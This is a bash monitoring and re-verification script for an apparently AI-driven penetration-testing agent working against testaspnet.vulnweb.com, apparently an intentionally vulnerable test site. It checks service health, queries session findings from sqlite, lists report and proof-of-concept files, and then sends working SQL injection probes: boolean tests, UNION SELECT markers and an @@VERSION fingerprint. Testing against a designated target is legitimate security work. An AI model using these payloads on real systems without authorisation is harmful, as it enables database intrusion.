set +e
DB=/root/.local/share/cyberstrike/cyberstrike.db
E=/root/engagements/testaspnet.vulnweb.com
Q() { timeout 12 sqlite3 -cmd ".timeout 4000" "$DB" "$1" 2>&1; }

echo "########## 1. INFRA ##########"
echo "service=$(systemctl is-active cyberstrike) shim=$(systemctl is-active ollama-shim)"
echo "api=$(curl -s -o /dev/null -w '%{http_code}' -m 8 http://127.0.0.1:4096/session)"
echo "runners=$(pgrep -fc cs-run.sh)  load=$(cut -d' ' -f1-3 /proc/loadavg)"
echo "helpers: $(ls -l /usr/local/bin/exploit-save /usr/local/bin/exploit-index 2>/dev/null | wc -l)/2"
echo "rules_bytes=$(wc -c < /root/AGENTS.md)  sections=$(grep -c '^## ' /root/AGENTS.md)"
grep -c '^## 15. Exploitation' /root/AGENTS.md | sed 's/^/rule15_copies_root=/'

echo
echo "########## 2. MISSION ##########"
S=ses_e1cdc499fffe0b6owhskZdfz0p
Q "select 'start='||datetime(min(time_created)/1000,'unixepoch','localtime')||'  end='||datetime(max(time_created)/1000,'unixepoch','localtime') from part where session_id='$S';"
echo "tools=$(Q "select count(*) from part where session_id='$S' and json_extract(data,'\$.type')='tool';")"
echo "--- tally ---"
Q "select t||' x'||c from (select coalesce(json_extract(data,'\$.tool'),'?') t, count(*) c from part where session_id='$S' and json_extract(data,'\$.type')='tool' group by t) order by c desc;"
echo "--- findings ---"
Q "select 'vulns='||count(*) from vulnerability where session_id='$S';"
Q "select severity||' | '||status||' | '||coalesce(endpoint,'-')||' | '||substr(title,1,50) from vulnerability where session_id='$S' order by time_created;"
echo "--- report calls ---"
Q "select substr(datetime(time_created/1000,'unixepoch','localtime'),12,8)||' => '||substr(replace(coalesce(json_extract(data,'\$.state.output'),''),char(10),' '),1,80) from part where session_id='$S' and json_extract(data,'\$.tool')='report_vulnerability' order by time_created;" | tail -6
echo "--- is it still running? ---"
Q "select case when exists(select 1 from message m where m.session_id='$S' and json_extract(m.data,'\$.role')='assistant' and json_extract(m.data,'\$.time.completed') is null) then 'unfinished' else 'completed' end;"

echo
echo "########## 3. ARTIFACTS ON DISK ##########"
find "$E" -type f -printf '%s\t%p\n' 2>/dev/null | sort -k2
echo "files=$(find "$E" -type f 2>/dev/null | wc -l)"
echo "--- REPORT.md present? ---"
if [ -f "$E/REPORT.md" ]; then
  echo "YES bytes=$(stat -c %s "$E/REPORT.md")"
  head -25 "$E/REPORT.md"
else
  echo "NO"
fi
echo "--- poc files ---"
find "$E" -type f -name 'poc_*' -printf '%s %p\n' 2>/dev/null

echo
echo "########## 4. SQLi RE-VERIFICATION (clean) ##########"
U=http://testaspnet.vulnweb.com/readnews.aspx
echo "--- baseline vs error ---"
for p in "1" "1'" "1 and 1=1" "1 and 1=2"; do
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1]))" "$p")
  sz=$(curl -s -o /tmp/x.bin -w '%{size_download}' --max-time 20 "$U?id=$enc")
  printf '  %-12s size=%-7s\n' "$p" "$sz"
done
echo "--- UNION: does any marker appear in the body? ---"
curl -s -G --data-urlencode "id=1 UNION SELECT 'ZZMARK1','ZZMARK2','ZZMARK3','ZZMARK4'" "$U" --max-time 25 -o /tmp/u.bin
echo "  size=$(stat -c %s /tmp/u.bin)  markers_found=$(grep -c 'ZZMARK' /tmp/u.bin)"
echo "--- what page is it? ---"
grep -oE 'HttpUnhandledException|ReadNews|<title>[^<]*</title>' /tmp/u.bin | sort -u | head -4
echo "--- TRUE UNION test: 4 cols with real data ---"
curl -s -G --data-urlencode "id=1 UNION SELECT NULL,NULL,@@VERSION,NULL" "$U" --max-time 25 -o /tmp/v.bin
echo "  size=$(stat -c %s /tmp/v.bin)"
grep -oE 'Microsoft SQL Server[^<]{0,40}' /tmp/v.bin | head -2
echo "  is_error_page=$(grep -c 'HttpUnhandledException' /tmp/v.bin)"
